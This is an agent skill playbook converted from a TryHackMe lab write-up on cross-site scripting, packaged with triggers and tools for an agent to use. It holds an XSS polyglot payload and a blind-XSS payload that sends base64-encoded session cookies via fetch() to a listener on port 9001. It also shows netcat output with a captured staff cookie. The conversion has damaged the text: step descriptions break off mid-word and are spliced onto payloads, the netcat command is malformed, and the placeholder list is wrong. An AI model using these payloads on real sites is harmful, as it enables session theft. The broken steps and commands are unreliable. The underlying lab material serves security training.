---
id: challenge-cross-site-scripting-361776
name: Cross site Scripting
description: Prerequisites: It's worth noting that because XSS is based on JavaScript, it would be helpful to have a basic understanding of the language. However, none of the examples is overly complicated—also, a basic understanding of Client-Server requests and responses. Cross-Site Scripting, better known as XSS in the cybersecurity community, is classified as an injection attack where malicious JavaScript gets injected into a web application with the intention of being executed by other users. In this room, you'll learn about the different XSS types, how to create XSS payloads, how to modify your paylo
category: web
triggers: [cross site scripting, xss, unknown, cross, site, scripting]
tools: [netcat, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-54d3d14ef707
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Cross site Scripting

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-54d3d14ef707.json` (`TECH-E8EB49C96A8FFAFA`)
**Source validation:** `imported`

## When to use

- Cross site Scripting
- xss
- Unknown

## Steps

### 1. Perfecting your payload

The payload is the JavaScript code we want to execute either on another user's browser or as a proof of concept to demonstrate a vulnerability in a website. Your payload could have many intentions, from just bringing up a JavaScript alert box to prove we can execute JavaScript on the target website to extracting information from the webpage or user's session. How your JavaScript payload gets reflected in a target website's code will determine the payload you need to use. To Explain this, click t Documented artifact: jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert('THM') )//%0D%0A%0d%0a//\x3csVg/\x3e

### 2. Practical Example (Blind XSS)

For the last task, we will go over a Blind XSS vulnerability. Ensure you terminate the previous machine and then click on the green Start Machine button on the right to load the Acme IT Support website. You’ll need to use the AttackBox using the blue button at the top of the page. Once loaded, open the link below inside the AttackBox’s Firefox browser to view the target website. https://10-10-129-59.p.thmlabs.com Click on the Customers tab on the top navigation bar and click the "Signup here" li Documented artifact: fetch('http://{target_ip}:9001?cookie=' + btoa(document.cookie) ); //thm based

### 3. Practical Example (Blind XSS) (command 2)

For the last task, we will go over a Blind XSS vulnerability. Ensure you terminate the previous machine and then click on the green Start Machine button on the right to load the Acme IT Support website. You’ll need to use the AttackBox using the blue button at the top of the page. Once loaded, open the link below inside the AttackBox’s Firefox browser to view the target website. https://10-10-129-59.p.thmlabs.com Click on the Customers tab on the top navigation bar and click the "Signup here" li

```bash
nc lvnp 9001
Listening on [0.0.0.0] (family 0, port 9001)
Connection from {target_ip} 42834 received!
GET /?cookie=c3RhZmYtc2Vzc2lvbj00QUIzMDVFNTU5NTUxOTc2OTNGMDFENkY4RkQyRDMyMQ== HTTP/1.1
Host: {target_ip}:9001
Connection: keep-alive
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/89.0.4389.72 Safari/537.36
Accept: */*
Origin: http://{target_ip}
Referer: http://{target_ip}/
Accept-Encoding: gzip, deflate
Accept-Language: en-US
```

## Placeholders to review

`GET`, `X11`, `KHTML`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
